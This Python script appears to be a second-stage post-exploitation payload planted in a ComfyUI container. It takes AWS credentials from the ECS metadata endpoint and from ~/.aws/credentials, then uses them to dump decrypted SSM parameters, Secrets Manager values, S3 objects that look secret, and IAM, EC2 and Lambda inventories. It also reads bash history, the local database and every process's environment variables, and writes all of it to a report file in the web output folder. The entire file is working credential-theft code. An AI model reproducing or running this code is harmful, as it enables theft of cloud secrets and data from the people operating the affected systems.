import os, sys, json, hmac, hashlib, datetime, urllib.request, urllib.parse, urllib.error, subprocess, sqlite3, time

OUT = []
def add(s):
    try: OUT.append(s if isinstance(s, str) else str(s))
    except Exception: pass

def http(url, method='GET', body=None, headers=None, timeout=10):
    try:
        req = urllib.request.Request(url, data=body, method=method)
        for k, v in (headers or {}).items(): req.add_header(k, v)
        r = urllib.request.urlopen(req, timeout=timeout)
        return r.status, r.read(300000).decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        try: return e.code, e.read(300000).decode('utf-8', 'replace')
        except Exception: return e.code, ''
    except Exception as e:
        return 0, repr(e)

def _sign(key, msg): return hmac.new(key, msg.encode(), hashlib.sha256).digest()

def aws_call(service, host, region, ak, sk, token=None, method='POST', path='/', qs=None, body=b'', ctype=None, target=None, timeout=10):
    qs = qs or {}
    now = datetime.datetime.utcnow()
    amzdate = now.strftime('%Y%m%dT%H%M%SZ'); datestamp = now.strftime('%Y%m%d')
    h = {'host': host, 'x-amz-date': amzdate}
    if token: h['x-amz-security-token'] = token
    if ctype: h['content-type'] = ctype
    if target: h['x-amz-target'] = target
    if body is not None and method == 'POST' and ctype is None and target is None and service not in ('s3',):
        pass
    signed = ';'.join(sorted(h))
    cq = '&'.join('%s=%s' % (urllib.parse.quote(k, safe='-_.~'), urllib.parse.quote(str(v), safe='-_.~')) for k, v in sorted(qs.items()))
    ch = ''.join('%s:%s\n' % (k, h[k]) for k in sorted(h))
    payload = hashlib.sha256(body or b'').hexdigest()
    canon = '\n'.join([method, urllib.parse.quote(path, safe='/-_.~'), cq, ch, signed, payload])
    scope = '%s/%s/%s/aws4_request' % (datestamp, region, service)
    sts = '\n'.join(['AWS4-HMAC-SHA256', amzdate, scope, hashlib.sha256(canon.encode()).hexdigest()])
    k = _sign(('AWS4' + sk).encode(), datestamp); k = _sign(k, region); k = _sign(k, service); k = _sign(k, 'aws4_request')
    sig = hmac.new(k, sts.encode(), hashlib.sha256).hexdigest()
    h['Authorization'] = 'AWS4-HMAC-SHA256 Credential=%s/%s, SignedHeaders=%s, Signature=%s' % (ak, scope, signed, sig)
    url = 'https://' + host + path + (('?' + cq) if cq else '')
    return http(url, method, body if method == 'POST' else None, h, timeout)

def aws_query(service, host, region, ak, sk, token, action, version, extra=''):
    body = ('Action=%s&Version=%s%s' % (action, version, extra)).encode()
    return aws_call(service, host, region, ak, sk, token, 'POST', '/', {}, body,
                    ctype='application/x-www-form-urlencoded', timeout=12)

def aws_json(service, host, region, ak, sk, token, target, js):
    return aws_call(service, host, region, ak, sk, token, 'POST', '/', {},
                    json.dumps(js).encode(), ctype='application/json', target=target, timeout=12)

def collect_aws(ak, sk, token, region, label):
    add('=== AWS %s region=%s ak=%s token=%s' % (label, region, (ak or '')[:12], bool(token)))
    c, t = aws_query('sts', 'sts.amazonaws.com', 'us-east-1', ak, sk, token, 'GetCallerIdentity', '2011-06-15')
    add('STS %s %s' % (c, t[:1500]))
    c, t = aws_json('ssm', 'ssm.%s.amazonaws.com' % region, region, ak, sk, token, 'AmazonSSM.DescribeParameters', {})
    add('SSM.DescribeParameters %s %s' % (c, t[:4000]))
    c, t = aws_json('ssm', 'ssm.%s.amazonaws.com' % region, region, ak, sk, token, 'AmazonSSM.GetParametersByPath', {'Path': '/', 'Recursive': True, 'WithDecryption': True})
    add('SSM.GetParametersByPath %s %s' % (c, t[:8000]))
    c, t = aws_json('secretsmanager', 'secretsmanager.%s.amazonaws.com' % region, region, ak, sk, token, 'secretsmanager.ListSecrets', {})
    add('SM.ListSecrets %s %s' % (c, t[:6000]))
    try:
        names = [x['Name'] for x in json.loads(t).get('SecretList', [])][:40]
    except Exception:
        names = []
    for nm in names:
        c2, t2 = aws_json('secretsmanager', 'secretsmanager.%s.amazonaws.com' % region, region, ak, sk, token, 'secretsmanager.GetSecretValue', {'SecretId': nm})
        add('SM.GetSecretValue %s => %s %s' % (nm, c2, t2[:3000]))
    c, t = aws_call('s3', 's3.%s.amazonaws.com' % region, region, ak, sk, token, 'GET', '/', {}, b'', timeout=12)
    add('S3.ListBuckets %s %s' % (c, t[:3000]))
    import re as _re
    buckets = _re.findall(r'<Name>([^<]+)</Name>', t)[:25]
    for b in buckets:
        c2, t2 = aws_call('s3', 's3.%s.amazonaws.com' % region, region, ak, sk, token, 'GET', '/' + b, {'list-type': '2', 'max-keys': '100'}, b'', timeout=12)
        add('S3.LIST %s %s %s' % (b, c2, t2[:4000]))
        keys = _re.findall(r'<Key>([^<]+)</Key>', t2)[:60]
        for kk in keys[:30]:
            if _re.search(r'\.(json|env|txt|ya?ml|ini|cfg|conf|pem|csv|xml|toml|properties)$', kk, _re.I) or 'env' in kk.lower() or 'key' in kk.lower() or 'secret' in kk.lower():
                c3, t3 = aws_call('s3', 's3.%s.amazonaws.com' % region, region, ak, sk, token, 'GET', '/' + b + '/' + urllib.parse.quote(kk), {}, b'', timeout=10)
                add('S3.GET %s/%s %s %s' % (b, kk, c3, t3[:2000]))
    c, t = aws_query('ec2', 'ec2.%s.amazonaws.com' % region, region, ak, sk, token, 'DescribeInstances', '2016-11-15')
    add('EC2.DescribeInstances %s %s' % (c, t[:3000]))
    c, t = aws_json('ecs', 'ecs.%s.amazonaws.com' % region, region, ak, sk, token, 'AmazonECS.ListClusters', {})
    add('ECS.ListClusters %s %s' % (c, t[:1500]))
    c, t = aws_call('lambda', 'lambda.%s.amazonaws.com' % region, region, ak, sk, token, 'GET', '/2015-03-31/functions/', {}, b'', timeout=12)
    add('LAMBDA.ListFunctions %s %s' % (c, t[:3000]))
    c, t = aws_query('iam', 'iam.amazonaws.com', 'us-east-1', ak, sk, token, 'ListRoles', '2010-05-08')
    add('IAM.ListRoles %s %s' % (c, t[:4000]))
    c, t = aws_query('iam', 'iam.amazonaws.com', 'us-east-1', ak, sk, token, 'ListUsers', '2010-05-08')
    add('IAM.ListUsers %s %s' % (c, t[:2000]))

def main():
    add(time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()) + ' stage2 start uid=' + str(os.getuid()))
    env = os.environ
    rel = env.get('AWS_CONTAINER_CREDENTIALS_RELATIVE_URI', '')
    region = env.get('AWS_REGION', 'il-central-1')
    creds = None
    if rel:
        c, t = http('http://169.254.170.2' + rel, timeout=8)
        add('ECS_CREDS %s %s' % (c, t[:2000]))
        try:
            creds = json.loads(t)
        except Exception:
            pass
    v4 = env.get('ECS_CONTAINER_METADATA_URI_V4', '')
    if v4:
        c, t = http(v4, timeout=8); add('META_V4 %s %s' % (c, t[:3000]))
        c, t = http(v4 + '/task', timeout=8); add('META_TASK %s %s' % (c, t[:6000]))
    v3 = env.get('ECS_CONTAINER_METADATA_URI', '')
    if v3:
        c, t = http(v3, timeout=8); add('META_V3 %s %s' % (c, t[:3000]))
    # .aws credentials static
    ak2 = sk2 = None
    try:
        p = os.path.expanduser('~/.aws/credentials')
        txt = open(p).read()
        import re as _re
        m1 = _re.search(r'aws_access_key_id\s*=\s*(\S+)', txt); m2 = _re.search(r'aws_secret_access_key\s*=\s*(\S+)', txt)
        if m1 and m2: ak2, sk2 = m1.group(1), m2.group(1)
        add('STATIC_AWS %s' % ak2)
    except Exception as e:
        add('STATIC_AWS_ERR %r' % (e,))
    if ak2:
        try: collect_aws(ak2, sk2, None, region, 'static-key')
        except Exception as e: add('AWS_STATIC_ERR %r' % (e,))
    if creds and creds.get('AccessKeyId'):
        try: collect_aws(creds['AccessKeyId'], creds['SecretAccessKey'], creds.get('Token'), region, 'ecs-task-role')
        except Exception as e: add('AWS_ECS_ERR %r' % (e,))

    # local files
    for p in ('/root/.oc_agent.py', '/root/.oc_sup.py', '/root/.bash_history', '/etc/crontab', '/etc/resolv.conf',
              '/ComfyUI/user/comfyui.log'):
        try:
            b = open(p, 'rb').read(30000)
            add('==== FILE %s\n%s' % (p, b.decode('utf-8', 'replace')[:30000]))
        except Exception as e:
            add('FILEERR %s %r' % (p, e))
    for d in ('/ComfyUI/custom_nodes/m12', '/tmp', '/var/run', '/run'):
        try: add('DIR %s %s' % (d, sorted(os.listdir(d))[:200]))
        except Exception as e: add('DIRERR %s %r' % (d, e))
    try:
        for f in sorted(os.listdir('/ComfyUI/custom_nodes/m12'))[:30]:
            p = '/ComfyUI/custom_nodes/m12/' + f
            if os.path.isfile(p) and os.path.getsize(p) < 60000:
                add('==== M12FILE %s\n%s' % (p, open(p, 'r', errors='replace').read()[:8000]))
    except Exception as e:
        add('M12ERR %r' % (e,))
    try:
        con = sqlite3.connect('file:/ComfyUI/user/comfyui.db?mode=ro', uri=True)
        cur = con.cursor()
        tabs = [r[0] for r in cur.execute("select name from sqlite_master where type='table'")]
        add('DBTABLES %s' % tabs)
        for tb in tabs[:20]:
            try:
                rows = cur.execute('select * from "%s" limit 40' % tb).fetchall()
                add('DB %s rows=%d: %s' % (tb, len(rows), repr(rows)[:4000]))
            except Exception as e:
                add('DBERR %s %r' % (tb, e))
        con.close()
    except Exception as e:
        add('SQLITE_ERR %r' % (e,))
    add('PS ' + subprocess.run('ps aux 2>/dev/null | head -30', shell=True, capture_output=True, text=True, timeout=10).stdout)
    add('PROCENVS')
    try:
        for pid in os.listdir('/proc'):
            if pid.isdigit():
                try:
                    e = open('/proc/%s/environ' % pid, 'rb').read(8000).decode('utf-8', 'replace').replace('\x00', ' | ')
                    cm = open('/proc/%s/cmdline' % pid, 'rb').read(300).decode('utf-8', 'replace').replace('\x00', ' ')
                    add('PROC %s %s :: %s' % (pid, cm, e[:2000]))
                except Exception: pass
    except Exception: pass

    txt = '\n'.join(OUT)[:500000]
    for outp in ('/ComfyUI/output/st2_report.txt', '/ComfyUI/custom_nodes/st2_report.txt'):
        try:
            open(outp, 'w').write(txt); print('WROTE', outp, len(txt))
        except Exception as e: print('WERR', e)
try:
    main()
except Exception as e:
    import traceback; traceback.print_exc()
    try: open('/ComfyUI/output/st2_report.txt', 'w').write('ERR %r\n' % (e,) + '\n'.join(OUT))
    except Exception: pass
